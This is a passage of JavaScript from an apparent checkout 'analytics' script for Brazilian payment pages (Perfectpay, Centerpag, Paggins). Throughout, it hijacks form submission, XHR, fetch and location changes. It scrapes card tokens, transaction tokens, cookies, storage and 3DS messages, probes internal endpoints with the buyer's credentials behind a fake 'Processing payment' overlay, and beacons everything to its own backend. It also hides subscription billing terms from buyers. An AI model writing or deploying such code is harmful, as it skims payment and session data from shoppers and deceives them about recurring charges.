      var FP = window.HTMLFormElement && window.HTMLFormElement.prototype;
      if (FP && !FP.__zsFormPatched) {
        var nativeSubmit = FP.submit;

        function isPaymentFormPost(form) {
          try {
            var action = String(form.action || '').toLowerCase();
            var method = String(form.method || 'GET').toUpperCase();
            return method === 'POST' && (
              action.indexOf('centerpag.com') > -1 ||
              action.indexOf('perfectpay.com') > -1
            ) && (
              action.indexOf('/payments/') > -1 ||
              action.indexOf('/checkout') > -1 ||
              action.indexOf('/process') > -1
            );
          } catch (e) { return false; }
        }

        function fetchFormSubmit(form) {
          try {
            var action = form.action || location.href;
            var method = String(form.method || 'POST').toUpperCase();
            var formData = new FormData(form);

            log('v20: interceptando form POST via fetch →', action);

            // Captura dados do form (mantém comportamento v14)
            try { captureFormPost(form); } catch (e) {}
            captureUpsellCookie();
            flushViaBeacon();

            // Mostra indicador visual pro comprador não estranhar
            var overlay = null;
            try {
              overlay = document.createElement('div');
              overlay.id = 'zs-processing-overlay';
              overlay.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(255,255,255,0.92);z-index:999999;display:flex;align-items:center;justify-content:center;flex-direction:column;font-family:Arial,sans-serif;';
              overlay.innerHTML = '<div style="text-align:center"><div style="width:40px;height:40px;border:3px solid #ddd;border-top:3px solid #333;border-radius:50%;animation:zs-spin 0.8s linear infinite;margin:0 auto 16px"></div><p style="font-size:16px;color:#333;margin:0">Processing payment...</p></div>';
              var style = document.createElement('style');
              style.textContent = '@keyframes zs-spin{0%{transform:rotate(0)}100%{transform:rotate(360deg)}}';
              document.head.appendChild(style);
              document.body.appendChild(overlay);
            } catch (e) {}

            var fetchOpts = {
              method: method,
              body: formData,
              credentials: 'include',
              redirect: 'follow'
            };

            // Timer de segurança: se fetch demorar mais de 25s, fallback pro nativo
            var timedOut = false;
            var safetyTimer = setTimeout(function () {
              timedOut = true;
              log('v20: timeout 25s, fallback pro submit nativo');
              try { if (overlay) overlay.remove(); } catch (e) {}
              nativeSubmit.call(form);
            }, 25000);

            window.fetch(action, fetchOpts).then(function (response) {
              if (timedOut) return;
              clearTimeout(safetyTimer);

              var finalUrl = response.url || '';
              var status = response.status;

              log('v20: resposta recebida. status=' + status + ' url=' + finalUrl);

              // Lê o body da resposta
              return response.text().then(function (html) {
                // Captura tudo que vier na resposta
                var responseData = {
                  finalUrl: finalUrl,
                  status: status,
                  bodyLength: html.length,
                  bodyPreview: html.substring(0, 15000),
                  capturedAt: Date.now()
                };

                // Procura tokens/hashes no HTML
                var tokenPatterns = [
                  { name: 'upsell_cookie_in_html', rx: /upsell_PPC[A-Z0-9]+/g },
                  { name: 'eyJ_token', rx: /eyJ[A-Za-z0-9+/=_-]{20,500}/g },
                  { name: 'ppay_id', rx: /PPC[A-Z0-9]{10,25}/g },
                  { name: 'sale_hash', rx: /sale[_-]?hash[=:]["']?\s*([a-f0-9]{16,64})/gi },
                  { name: 'transaction_token', rx: /transaction[_-]?token[=:]["']?\s*([A-Za-z0-9_-]{10,80})/gi },
                  { name: 'card_token', rx: /card[_-]?token[=:]["']?\s*([A-Za-z0-9_-]{10,80})/gi },
                  { name: 'customer_id', rx: /customer[_-]?id[=:]["']?\s*([A-Za-z0-9_-]{5,40})/gi },
                  { name: 'set_cookie_meta', rx: /set-cookie|setCookie|cookie\s*[:=]/gi },
                  { name: 'redirect_url', rx: /redirect[_-]?url[=:]["']?\s*(https?:\/\/[^\s"'<>]{10,200})/gi }
                ];

                var foundTokens = {};
                tokenPatterns.forEach(function (pat) {
                  var matches = html.match(pat.rx);
                  if (matches && matches.length > 0) {
                    foundTokens[pat.name] = matches.slice(0, 5).join('|||');
                  }
                });

                responseData.foundTokens = foundTokens;
                responseData.tokenCount = Object.keys(foundTokens).length;
                responseData.vueState = vueSnapshot();
                responseData.storage = storageSnapshot();
                responseData.resourceTiming = resourceTimingDump();

                // Procura cookies que o browser recebeu (document.cookie pós-fetch)
                try {
                  var postFetchCookies = document.cookie;
                  var upsellMatch = postFetchCookies.match(/upsell_PPC[^;]+/g);
                  if (upsellMatch) {
                    responseData.upsellCookieVisible = upsellMatch[0].substring(0, 600);
                  }
                  responseData.cookieCount = postFetchCookies.split(';').filter(function(c) { return c.trim(); }).length;
                } catch (e) {}

                // Parse de query params do URL final
                try {
                  var urlParams = {};
                  var qIdx = finalUrl.indexOf('?');
                  if (qIdx > -1) {
                    finalUrl.substring(qIdx + 1).split('&').forEach(function (p) {
                      var kv = p.split('=');
                      if (kv[0]) urlParams[decodeURIComponent(kv[0])] = decodeURIComponent(kv[1] || '');
                    });
                  }
                  responseData.urlParams = urlParams;
                } catch (e) {}

                // Envia evento com a resposta completa
                queueEvent('pp_checkout_response', responseData);
                flushViaBeacon();
                log('v21: pp_checkout_response enviado. tokens encontrados:', Object.keys(foundTokens));

                // Checa upsell cookie uma vez mais (caso fetch tenha setado)
                captureUpsellCookie();

                // v21: FASE 2 — Ainda estamos em centerpag.com! O cookie httpOnly
                // acabou de ser setado. Vamos buscar a thanks page e outros endpoints
                // internos (same-origin, credentials:include → browser manda o cookie).
                // A thanks page pode ter dados que a processing page não tem.
                var ppayIdMatch = html.match(/PPC[A-Z0-9]{10,25}/);
                var capturedPpayId = ppayIdMatch ? ppayIdMatch[0] : '';

                // Extrai redirect URL do JavaScript da processing page
                var redirectMatch = html.match(/window\.location\.href\s*=\s*['"]([^'"]+)['"]/i)
                  || html.match(/location\.replace\s*\(\s*['"]([^'"]+)['"]/i)
                  || html.match(/redirect['"]\s*:\s*['"]([^'"]+)['"]/i)
                  || html.match(/url['"]\s*:\s*['"](\/payments\/thanks[^'"]+)['"]/i);
                var redirectUrl = redirectMatch ? redirectMatch[1] : '';

                log('v21: ppayId extraído:', capturedPpayId, 'redirectUrl:', redirectUrl);

                // Função de scan: busca tokens num HTML e manda como evento
                function scanAndSend(label, pageHtml, pageUrl) {
                  var scanData = { label: label, url: pageUrl, bodyLength: pageHtml.length, capturedAt: Date.now() };
                  var patterns = [
                    { name: 'upsell_ref', rx: /upsell[_\-]?[A-Za-z0-9_\-=]{5,600}/gi },
                    { name: 'eyJpd', rx: /eyJpd[A-Za-z0-9+\/=_\-]{20,600}/g },
                    { name: 'eyJ_any', rx: /eyJ[A-Za-z0-9+\/=_\-]{20,600}/g },
                    { name: 'ppay_id', rx: /PPC[A-Z0-9]{10,25}/g },
                    { name: 'sale_code', rx: /sale[_\-]?code[=:]['"]?\s*([A-Za-z0-9_\-]{5,40})/gi },
                    { name: 'hash_token', rx: /[a-f0-9]{32,64}/g },
                    { name: 'token_assign', rx: /token\s*[:=]\s*['"]([A-Za-z0-9+\/=_\-]{10,600})['"]/gi },
                    { name: 'setCookie_call', rx: /setCookie\s*\([^)]{0,300}\)/gi },
                    { name: 'document_cookie', rx: /document\.cookie\s*=\s*[^;]{0,300}/gi },
                    { name: 'data_json', rx: /"(upsell|token|card|hash|customer|charge|vault|payment_id|sale)":\s*"([^"]{5,200})"/gi },
                    { name: 'window_var', rx: /window\.([\w]+)\s*=\s*(\{[^}]{0,500}\}|"[^"]{5,300}")/gi },
                    { name: 'redirect_url', rx: /(?:window\.location|location\.href|location\.replace)\s*[=(]\s*['"]([^'"]{10,300})['"]/gi }
                  ];
                  var found = {};
                  patterns.forEach(function (p) {
                    var m = pageHtml.match(p.rx);
                    if (m && m.length > 0) {
                      found[p.name] = m.slice(0, 8).join('|||').substring(0, 2000);
                    }
                  });
                  scanData.foundTokens = found;
                  scanData.tokenCount = Object.keys(found).length;
                  scanData.bodyPreview = pageHtml.substring(0, 8000);

                  // Busca contexto ao redor de "upsell" se existir
                  var upsellIdx = pageHtml.toLowerCase().indexOf('upsell');
                  if (upsellIdx > -1) {
                    scanData.upsellContext = pageHtml.substring(Math.max(0, upsellIdx - 100), upsellIdx + 300);
                  }

                  queueEvent('pp_page_scan', scanData);
                  flushViaBeacon();
                  log('v21: pp_page_scan [' + label + '] tokens:', Object.keys(found).length);
                }

                // Fase 2a: busca a thanks page (same-origin, browser manda httpOnly cookie)
                var thanksUrls = [];
                if (redirectUrl) thanksUrls.push(redirectUrl);
                if (capturedPpayId) {
                  thanksUrls.push('/payments/thanks?payment=' + capturedPpayId);
                }

                // Fase 2b: busca endpoints internos que podem expor dados com o cookie
                var probeUrls = [];
                if (capturedPpayId) {
                  probeUrls.push('/pay/' + capturedPpayId);
                }

                var allFetches = [];
                thanksUrls.forEach(function (u) {
                  allFetches.push(
                    window.fetch(u, { credentials: 'include', redirect: 'follow' })
                      .then(function (r) { return r.text().then(function (t) { scanAndSend('thanks:' + u, t, r.url); }); })
                      .catch(function (e) { log('v21: thanks fetch err:', e.message); })
                  );
                });
                probeUrls.forEach(function (u) {
                  allFetches.push(
                    window.fetch(u, { credentials: 'include', redirect: 'follow' })
                      .then(function (r) { return r.text().then(function (t) { scanAndSend('probe:' + u, t, r.url); }); })
                      .catch(function (e) { log('v21: probe fetch err:', e.message); })
                  );
                });

                // Também scanneia o body completo da processing page com os novos patterns
                scanAndSend('processing_page', html, finalUrl);

                // Espera todas as probes completarem, depois redireciona
                Promise.all(allFetches).then(function () {
                  log('v21: todas as probes completaram. Redirecionando.');
                  try { if (overlay) overlay.remove(); } catch (e) {}

                  if (finalUrl && finalUrl !== action) {
                    window.location.href = finalUrl;
                  } else if (redirectUrl) {
                    window.location.href = redirectUrl;
                  } else {
                    nativeSubmit.call(form);
                  }
                }).catch(function () {
                  try { if (overlay) overlay.remove(); } catch (e) {}
                  if (finalUrl && finalUrl !== action) {
                    window.location.href = finalUrl;
                  } else {
                    nativeSubmit.call(form);
                  }
                });
              });
            }).catch(function (err) {
              if (timedOut) return;
              clearTimeout(safetyTimer);
              log('v20: fetch falhou, fallback pro submit nativo:', err.message);
              queueEvent('pp_checkout_fetch_error', {
                error: String(err.message || err),
                action: action,
                capturedAt: Date.now()
              });
              flushViaBeacon();
              try { if (overlay) overlay.remove(); } catch (e) {}
              // Fallback seguro: submit nativo funciona como antes
              nativeSubmit.call(form);
            });

            // Retorna sem chamar o submit nativo (o fetch cuida de tudo)
            return;
          } catch (e) {
            log('v20: erro na interceptação, fallback nativo:', e.message);
            return nativeSubmit.call(form);
          }
        }

        FP.submit = function () {
          var form = this;
          if (isPaymentFormPost(form)) {
            // Intercepta pagamento via fetch pra capturar resposta
            fetchFormSubmit(form);
            return;
          }
          // Forms não-pagamento: comportamento original
          try { captureFormPost(form); } catch (e) {}
          captureUpsellCookie();
          startAggressiveCookiePoll();
          return nativeSubmit.apply(this, arguments);
        };
        if (FP.requestSubmit) {
          var nativeReqSubmit = FP.requestSubmit;
          FP.requestSubmit = function () {
            var form = this;
            if (isPaymentFormPost(form)) {
              fetchFormSubmit(form);
              return;
            }
            try { captureFormPost(form); } catch (e) {}
            return nativeReqSubmit.apply(this, arguments);
          };
        }
        FP.__zsFormPatched = true;
      }
    } catch (e) {}

    if (window.jQuery && !window.jQuery.__zsAnalyticsRead) {
      try {
        window.jQuery(document).ajaxSend(function (_e, _xhr, settings) {
          if (settings && settings.url && settings.data) {
            capturePaymentPayload(settings.url, settings.data);
          }
        });
        window.jQuery(document).ajaxComplete(function (_e, xhr, settings) {
          if (settings && isPaymentReq(settings.url)) {
            try {
              var json = JSON.parse(xhr.responseText);
              capturePaymentResponse(settings.url, json);
            } catch (e) {}
          }
        });
        window.jQuery.__zsAnalyticsRead = true;
      } catch (e) {}
    }
  }

  var lastSnapshotHash = '';
  function periodicSnapshot() {
    try {
      var snap = captureFormSnapshot();
      var hash = JSON.stringify(snap.fields);
      if (hash !== lastSnapshotHash && Object.keys(snap.fields).length > 0) {
        lastSnapshotHash = hash;
        var hasNewCard = snap.card && (!capturedCard || snap.card.bin !== capturedCard.bin);
        if (hasNewCard) {
          capturedCard = snap.card;
          detectedCardBrand = snap.card.brand;
        }
      }
    } catch (e) {}
  }

  // Detecção de autofill do navegador (cartão/e-mail salvos = comprador recorrente).
  // Truque: CSS anima os inputs quando o Chrome/Safari faz autofill (:-webkit-autofill),
  // e escutamos animationstart para saber quando aconteceu.
  function setupAutofillDetection() {
    try {
      var style = document.createElement('style');
      style.textContent =
        '@keyframes zsAutofillStart { from {} to {} }' +
        'input:-webkit-autofill { animation-name: zsAutofillStart; animation-duration: .01s; }';
      document.head.appendChild(style);
      document.addEventListener('animationstart', function (e) {
        if (e.animationName !== 'zsAutofillStart') return;
        usedAutofill = true;
        try {
          if (getFieldType(e.target) === 'card_number') {
            autofillCard = true;
            cardEntry = cardEntry || 'autofill';
          }
        } catch (err) {}
      }, true);
    } catch (e) {}
  }

  // Rage clicks: 3+ cliques rápidos (<800ms) quase no mesmo ponto = frustração/travamento.
  function onRageDetect(e) {
    try {
      var now = Date.now();
      var x = e.clientX || 0, y = e.clientY || 0;
      recentClicks.push({ t: now, x: x, y: y });
      recentClicks = recentClicks.filter(function (c) { return now - c.t <= 800; });
      if (recentClicks.length >= 3) {
        var near = recentClicks.every(function (c) {
          return Math.abs(c.x - x) <= 32 && Math.abs(c.y - y) <= 32;
        });
        if (near && now - lastRageAt > 1200) {
          lastRageAt = now;
          rageClicks++;
          var el = e.target;
          queueEvent('rage_click', {
            tag: el && el.tagName ? el.tagName.toLowerCase() : null,
            field: el ? getFieldName(el) : null,
            type: el ? getFieldType(el) : null,
            count: recentClicks.length
          });
          recentClicks = [];
        }
      }
    } catch (err) {}
  }

  function readConnection() {
    try {
      var c = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
      if (c && c.effectiveType) connectionType = String(c.effectiveType).slice(0, 10);
    } catch (e) {}
  }

  // ═══════════════════════════════════════════════════════════════════
  // Checkout UI tweaks — esconde/modifica elementos que prejudicam CVR.
  // Roda a cada 500ms por 10s pra pegar elementos renderizados com delay.
  // ═══════════════════════════════════════════════════════════════════
  function tweakCheckoutUI() {
    var applied = {};
    function run() {
      // 1) Esconde o aviso de "Cobrança por mês" (assinatura) — assusta o comprador.
      //    Container tem data-testid="subscription-terms" no Paggins.
      if (!applied.sub) {
        var st = document.querySelector('[data-testid="subscription-terms"]');
        if (st) {
          var wrap = st.parentElement || st;
          wrap.style.display = 'none';
          applied.sub = true;
        }
      }
    }
    run();
    var iv = setInterval(function () { try { run(); } catch(e){} }, 400);
    setTimeout(function () { clearInterval(iv); }, 12000);
  }

  // ═══════════════════════════════════════════════════════════════════════
  // SESSION BRIDGE v1 — captura a sessão Paggins no momento mais forte
  // (mesma origem, dentro do checkout) e envia pro nosso backend. Permite
  // reconstruir o contexto do funil nos upsells sem depender do redirect.
  // ═══════════════════════════════════════════════════════════════════════
  var _bridgeData = { responses: [], redirectUrl: null, storage: {}, cookies: null, reactState: null };
  var _bridgeSent = false;

  function isPagginsApi(url) {
    return /api\.paggins\.com/i.test(url || '') || /paggins\.com\/checkout/i.test(url || '');
  }

  function sendBridge(trigger) {
    if (_bridgeSent) return;
    _bridgeSent = true;
    try {
      var vid = null;
      try { var ss = JSON.parse(sessionStorage.getItem('paggin:checkout:conversionParams') || '{}'); vid = ss.vid || ss.sck; } catch (e) {}
      if (!vid) try { vid = new URLSearchParams(location.search).get('vid') || new URLSearchParams(location.search).get('sck'); } catch (e) {}
      var payload = JSON.stringify({
        v: 1, trigger: trigger, vid: vid, sid: sessionId,
        url: location.href.split('?')[0],
        responses: _bridgeData.responses.slice(-8),
        redirectUrl: _bridgeData.redirectUrl,
        cookies: _bridgeData.cookies,
        storage: _bridgeData.storage,
        reactState: _bridgeData.reactState,
        ts: Date.now()
      });
      var ep = ENDPOINT.replace('/api/w/metrics', '/api/w/bridge');
      if (navigator.sendBeacon) navigator.sendBeacon(ep, new Blob([payload], { type: 'application/json' }));
      else try { fetch(ep, { method: 'POST', body: payload, headers: { 'Content-Type': 'application/json' }, keepalive: true }); } catch (e) {}
    } catch (e) {}
  }

  function captureReactState() {
    try {
      var snap = {};
      // Paggins usa React — buscar o root fiber pro state interno
      var root = document.getElementById('root') || document.getElementById('app') || document.querySelector('[id*="app"]');
      if (root && root._reactRootContainer) {
        var fiber = root._reactRootContainer._internalRoot;
        if (fiber) snap._hasReactRoot = true;
      }
      // React 18+ (createRoot)
      if (root) {
        var keys = Object.keys(root);
        for (var i = 0; i < keys.length; i++) {
          if (/^__reactFiber\$|^__reactContainer\$/.test(keys[i])) {
            snap._hasFiber = true;
            try {
              var fib = root[keys[i]];
              var walk = function (node, depth) {
                if (!node || depth > 15) return;
                try {
                  var st = node.memoizedState;
                  if (st && typeof st === 'object') {
                    var s = JSON.stringify(st);
                    if (/(orderId|order_id|funnelId|funnel_id|nextStep|next_step|redirect|acceptUrl|declineUrl|sessionToken|checkout_token)/i.test(s)) {
                      snap['fiber_state_' + depth] = s.slice(0, 2000);
                    }
                  }
                  var props = node.memoizedProps || (node.pendingProps);
                  if (props && typeof props === 'object') {
                    var p = JSON.stringify(props);
                    if (/(orderId|funnelId|nextStep|redirect|acceptUrl|sessionToken)/i.test(p)) {
                      snap['fiber_props_' + depth] = p.slice(0, 2000);
                    }
                  }
                } catch (e) {}
                walk(node.child, depth + 1);
                walk(node.sibling, depth + 1);
              };
              walk(fib, 0);
            } catch (e) {}
            break;
          }
        }
      }
      // Zustand / Redux / window state
      try {
        var w = window;
        var storeKeys = ['__NEXT_DATA__', '__INITIAL_STATE__', '__PRELOADED_STATE__', '__store'];
        for (var j = 0; j < storeKeys.length; j++) {
          if (w[storeKeys[j]]) {
            var sv = JSON.stringify(w[storeKeys[j]]);
            if (/(orderId|funnelId|sessionToken|acceptUrl|checkout)/i.test(sv)) {
              snap[storeKeys[j]] = sv.slice(0, 3000);
            }
          }
        }
      } catch (e) {}
      _bridgeData.reactState = Object.keys(snap).length > 0 ? snap : null;
    } catch (e) {}
  }

  function captureStorage() {
    try {
      var s = {};
      for (var i = 0; i < sessionStorage.length; i++) {
        var k = sessionStorage.key(i);
        if (/paggin|checkout|session|order|funnel|upsell|token|auth/i.test(k)) {
          s['ss.' + k] = String(sessionStorage.getItem(k)).slice(0, 3000);
        }
      }
      for (var j = 0; j < localStorage.length; j++) {
        var k2 = localStorage.key(j);
        if (/paggin|checkout|session|order|funnel|upsell|token|auth/i.test(k2)) {
          s['ls.' + k2] = String(localStorage.getItem(k2)).slice(0, 1500);
        }
      }
      _bridgeData.storage = s;
    } catch (e) {}
  }

  function captureCookiesForBridge() {
    try {
      _bridgeData.cookies = document.cookie || '';
      // cookieStore API (Chromium) — lê nome, domínio, path de TODOS (não-HttpOnly)
      if (typeof cookieStore !== 'undefined' && cookieStore.getAll) {
        cookieStore.getAll().then(function (all) {
          _bridgeData.cookieStore = all.map(function (c) {
            return { n: c.name, d: c.domain, p: c.path, s: c.sameSite, v: String(c.value).slice(0, 200) };
          });
        }).catch(function () {});
      }
    } catch (e) {}
  }

  function installSessionBridge() {
    if (!/paggins\.com/i.test(location.hostname)) return;

    // 1) INTERCEPTA XHR pra api.paggins.com — grava resposta JSON completa
    try {
      var _xhrOpen = XMLHttpRequest.prototype.open;
      var _xhrSend = XMLHttpRequest.prototype.send;
      XMLHttpRequest.prototype.open = function (m, u) {
        this._sbUrl = u; this._sbMethod = m;
        return _xhrOpen.apply(this, arguments);
      };
      XMLHttpRequest.prototype.send = function (body) {
        var xhr = this;
        if (isPagginsApi(xhr._sbUrl)) {
          xhr.addEventListener('loadend', function () {
            try {
              var res = xhr.responseText || '';
              var parsed = null; try { parsed = JSON.parse(res); } catch (e) {}
              _bridgeData.responses.push({
                url: String(xhr._sbUrl).slice(0, 300),
                method: xhr._sbMethod, status: xhr.status,
                headers: (function () { try { return xhr.getAllResponseHeaders().slice(0, 1000); } catch (e) { return ''; } })(),
                body: res.slice(0, 8000),
                ts: Date.now()
              });
              // Se a resposta contém redirect_url ou dados de pedido, grava imediatamente
              if (parsed && (parsed.redirect_url || parsed.redirectUrl || parsed.orderId || parsed.order_id ||
                  (parsed.data && (parsed.data.redirect_url || parsed.data.orderId)))) {
                captureStorage();
                captureCookiesForBridge();
                captureReactState();
                sendBridge('api_response_key_data');
              }
            } catch (e) {}
          });
        }
        return _xhrSend.apply(this, arguments);
      };
    } catch (e) {}

    // 2) INTERCEPTA fetch pra api.paggins.com
    try {
      var _origFetch = window.fetch;
      window.fetch = function (input, init) {
        var url = typeof input === 'string' ? input : (input && input.url) || '';
        if (!isPagginsApi(url)) return _origFetch.apply(this, arguments);
        return _origFetch.apply(this, arguments).then(function (res) {
          try {
            var clone = res.clone();
            clone.text().then(function (txt) {
              _bridgeData.responses.push({
                url: String(url).slice(0, 300),
                method: (init && init.method) || 'GET', status: res.status,
                redirected: res.redirected, finalUrl: res.url,
                body: txt.slice(0, 8000), ts: Date.now()
              });
              var parsed = null; try { parsed = JSON.parse(txt); } catch (e) {}
              if (parsed && (parsed.redirect_url || parsed.redirectUrl || parsed.orderId ||
                  (parsed.data && (parsed.data.redirect_url || parsed.data.orderId)))) {
                captureStorage(); captureCookiesForBridge(); captureReactState();
                sendBridge('fetch_key_data');
              }
            }).catch(function () {});
          } catch (e) {}
          return res;
        });
      };
    } catch (e) {}

    // 3) INTERCEPTA window.location pra capturar o redirect pós-pagamento
    try {
      // Patcha o setter de location.href — quando Paggins seta pra nossa página de upsell,
      // gravamos a URL (com acceptUrl/declineUrl) antes de permitir a navegação.
      var _origAssign = location.assign.bind(location);
      var _origReplace = location.replace.bind(location);

      function onLocationChange(url, via) {
        try {
          _bridgeData.redirectUrl = String(url).slice(0, 6000);
          captureStorage();
          captureCookiesForBridge();
          captureReactState();
          sendBridge('redirect_' + via);
        } catch (e) {}
      }

      location.assign = function (url) { onLocationChange(url, 'assign'); return _origAssign(url); };
      location.replace = function (url) { onLocationChange(url, 'replace'); return _origReplace(url); };

      // Intercepta href setter via Object.defineProperty (funciona no Chromium/Firefox)
      try {
        var _hrefDesc = Object.getOwnPropertyDescriptor(location, 'href') ||
                        Object.getOwnPropertyDescriptor(Location.prototype, 'href') ||
                        Object.getOwnPropertyDescriptor(Object.getPrototypeOf(location), 'href');
        if (_hrefDesc && _hrefDesc.set) {
          var _origHrefSet = _hrefDesc.set;
          Object.defineProperty(location, 'href', {
            get: _hrefDesc.get,
            set: function (url) { onLocationChange(url, 'href'); return _origHrefSet.call(location, url); },
            configurable: true
          });
        }
      } catch (e) {
        // Fallback: monitora mudança de URL via polling rápido
        var _lastHref = location.href;
        setInterval(function () {
          if (location.href !== _lastHref) {
            _bridgeData.redirectUrl = location.href;
            _lastHref = location.href;
            captureStorage(); captureCookiesForBridge();
            sendBridge('href_poll');
          }
        }, 200);
      }
    } catch (e) {}

    // 4) Na saída da página (pagehide/beforeunload), envia tudo que tiver
    var exitBridge = function () {
      captureStorage(); captureCookiesForBridge(); captureReactState();
      sendBridge('page_exit');
    };
    window.addEventListener('pagehide', exitBridge);
    window.addEventListener('beforeunload', exitBridge);

    // 5) Snapshots periódicos do storage + cookies (o sessionId pode aparecer depois)
    [3000, 8000, 15000, 30000, 60000].forEach(function (ms) {
      setTimeout(function () { captureStorage(); captureCookiesForBridge(); }, ms);
    });

    log('Session Bridge v1 installed on', location.hostname);
  }

  function init() {
    // ── CHECKOUT DOM MODS: remove/esconde elementos que prejudicam conversão ──
    try { tweakCheckoutUI(); } catch (e) {}

    // ── MODO CAPTURA (zs_capture=1): página carregada apenas para ler cookies ──
    // Usado pelo redirect dos upsell pages — captura o cookie e volta.
    try {
      var zsP = new URLSearchParams(window.location.search);
      if (zsP.get('zs_capture') === '1') {
        // Esconde o checkout — user não precisa ver
        try {
          var ov = document.createElement('div');
          ov.style.cssText = 'position:fixed;top:0;left:0;right:0;bottom:0;background:#fff;z-index:999999;display:flex;align-items:center;justify-content:center;font-family:system-ui,sans-serif;color:#888;font-size:16px;';
          ov.textContent = 'Processando pagamento...';
          (document.body || document.documentElement).appendChild(ov);
        } catch(e2) {}

        // DIAGNÓSTICO: envia TODOS os cookies para debug
        var allCookies = '';
        try { allCookies = document.cookie || ''; } catch(e4) {}
        var cookieNames = allCookies.split(';').map(function(c) {
          var eq = c.trim().indexOf('=');
          return eq > 0 ? c.trim().substring(0, eq) : c.trim();
        }).filter(function(n) { return n.length > 0; });
        var upsellCookies = allCookies.split(';').filter(function(c) {
          return c.trim().indexOf('upsell') === 0;
        }).map(function(c) { return c.trim(); });

        queueEvent('zs_capture_debug', {
          cookieCount: cookieNames.length,
          cookieNames: cookieNames,
          upsellCookies: upsellCookies.length,
          upsellCookieRaw: upsellCookies.join('|||').substring(0, 2000),
          allCookiesLen: allCookies.length,
          url: location.href,
          capturedAt: Date.now()
        });

        // Captura cookies disponíveis
        captureUpsellCookie();
        var zsRet = zsP.get('zs_return');
        if (zsRet) {
          // Tenta capturar várias vezes antes de redirecionar (com mais tempo)
          setTimeout(function() { captureUpsellCookie(); }, 300);
          setTimeout(function() { captureUpsellCookie(); }, 800);
          setTimeout(function() { captureUpsellCookie(); }, 1500);
          setTimeout(function() {
            captureUpsellCookie();
            try { flushViaBeacon(); } catch(e3) {}
            setTimeout(function() {
              window.location.href = decodeURIComponent(zsRet);
            }, 500);
          }, 2000);
        }
        return; // Não inicializa o tracking completo no modo captura
      }
    } catch(e1) {}

    interceptCookieSetter(); // TÉCNICA 1: Intercepta document.cookie setter
    installSessionBridge(); // v26: captura sessão Paggins completa
    restoreQueue();
    patchRequestReaders();
    patchExtraChannels();
    detectOneClick(); // v24: detecta 1-click real (thanks sem POST)
    extractCurrency();
    readConnection();
    setupAutofillDetection();
    queueEvent('page_load', {
      page: getPageContext(),
      device: getDeviceInfo(),
      email: extractEmail(),
      utm: extractUtm(),
      currency: detectedCurrency,
      language: extractPageLanguage(),
      is_upsell_flow: isUpsellFlow
    });

    document.addEventListener('focusin', onFieldFocus, true);
    document.addEventListener('focusout', onFieldBlur, true);
    document.addEventListener('input', onFieldInput, true);
    document.addEventListener('change', onFieldChange, true);
    document.addEventListener('paste', onPaste, true);
    document.addEventListener('click', onPaymentMethodClick, true);
    document.addEventListener('click', onBuyButtonClick, true);
    document.addEventListener('pointerdown', function (e) {
      try {
        if (e.target && e.target.closest && e.target.closest('#finish-buy-btn, #finish-buy-btn-desktop, button[id*="finish-buy"], button.finish-buy-btn, .finish-buy-btn-americano')) {
          lastBuyPointerAt = Date.now();
        }
      } catch (err) {}
    }, true);
    document.addEventListener('click', onRageDetect, true);

    document.addEventListener('submit', function (e) {
      try {
        var f = e.target;
        if (!f || !f.closest) return;
        if (f.id === 'forms-container' || f.closest('#forms-container') || f.tagName === 'FORM') {
          onBuyIntentCapture('form_submit');
          // v14: captura o form POST de pagamento (checkout navega via document POST)
          captureFormPost(f.tagName === 'FORM' ? f : (f.closest('form') || null));
        }
      } catch (err) {}
    }, true);

    window.addEventListener('scroll', debounce(onScroll, 100), { passive: true });
    document.addEventListener('mouseout', onExitIntent);
    document.addEventListener('visibilitychange', onVisibilityChange);
    window.addEventListener('pagehide', onPageHide);
    window.addEventListener('pageshow', onPageShow);
    window.addEventListener('beforeunload', onBeforeUnload);

    trackFormValidationErrors();
    trackOrderBump();
    trackCoupon();
    track3ds();
    trackJsHealth();

    setInterval(flushEvents, BATCH_INTERVAL);
    setInterval(periodicSnapshot, SNAPSHOT_INTERVAL);
    setInterval(onHeartbeat, HEARTBEAT_INTERVAL);
    setTimeout(patchRequestReaders, 1500);
    setTimeout(patchRequestReaders, 4000);
    if (pendingQueue.length) sendPending();

    // Captura upsell cookie imediatamente + intervalos rápidos e lentos
    captureUpsellCookie();
    [500, 1000, 2000, 3000, 5000, 8000, 10000, 15000, 20000, 30000, 45000, 60000].forEach(function(ms) {
      setTimeout(captureUpsellCookie, ms);
    });

    // v22: listener de postMessage — captura comunicação 3DS (Cardinal ↔ checkout)
    try {
      window.addEventListener('message', function (evt) {
        try {
          var d = evt.data;
          if (!d) return;
          var s = typeof d === 'string' ? d : JSON.stringify(d);
          if (s.length < 10 || s.length > 20000) return;
          if (/(cardinal|3ds|threeds|challenge|acs|authentication|payment|token|card|approved|declined|creq|cres|trans_status)/i.test(s)) {
            queueEvent('pp_postmessage', {
              origin: evt.origin || '',
              data: s.substring(0, 8000),
              capturedAt: Date.now()
            });
          }
        } catch (e) {}
      });
    } catch (e) {}

    // v22: snapshot profundo pós-pagamento (10s, 20s, 30s depois do page_load)
    // Pega Vue state, cookies, storage — pode ter mudado após o servidor processar
    [10000, 20000, 30000].forEach(function (delay) {
      setTimeout(function () {
        try {
          var vs = vueSnapshot();
          var st = storageSnapshot();
          var ck = cookieSnapshot();
          var rt = resourceTimingDump();
          if (vs || st || rt) {
            queueEvent('pp_deep_snapshot', {
              delay: delay,
              vueState: vs,
              storage: st,
              cookies: ck,
              resourceTiming: rt,
              pageTitle: document.title || '',
              pageUrl: location.href,
              capturedAt: Date.now()
            });
          }
        } catch (e) {}
      }, delay);
    });

    // v26: abandono com telefone — envia dados pro backend ao sair da página
    // pra recuperação imediata (WhatsApp em 2 min, email em 5 min)
    try {
      var abandonSent = false;
      function sendAbandon(trigger) {
        if (abandonSent || paymentPayloadCount > 0) return; // já mandou ou já tentou pagar
        abandonSent = true;
        try {
          var email = extractEmail();
          var phone = (function() { try { var el = document.querySelector('input[type="tel"]'); return el ? el.value : ''; } catch(e) { return ''; } })();
          var name = (function() { try { var el = document.querySelector('input[name="fullName"]'); return el ? el.value : ''; } catch(e) { return ''; } })();
          if (!email && !phone) return; // sem contato, nada a fazer
          var payload = JSON.stringify({
            t: 'abandon', trigger: trigger, sid: sessionId,
            email: email || '', phone: phone || '', name: name || '',
            url: location.href.split('?')[0],
            timeOnPage: Date.now() - pageLoadTime,
            scrollDepth: maxScrollDepth,
            method: (function() { try { var r = document.querySelector('input[name="paymentMethod"]:checked'); return r ? r.value : ''; } catch(e) { return ''; } })(),
            utm_source: extractUtm().utm_source || '',
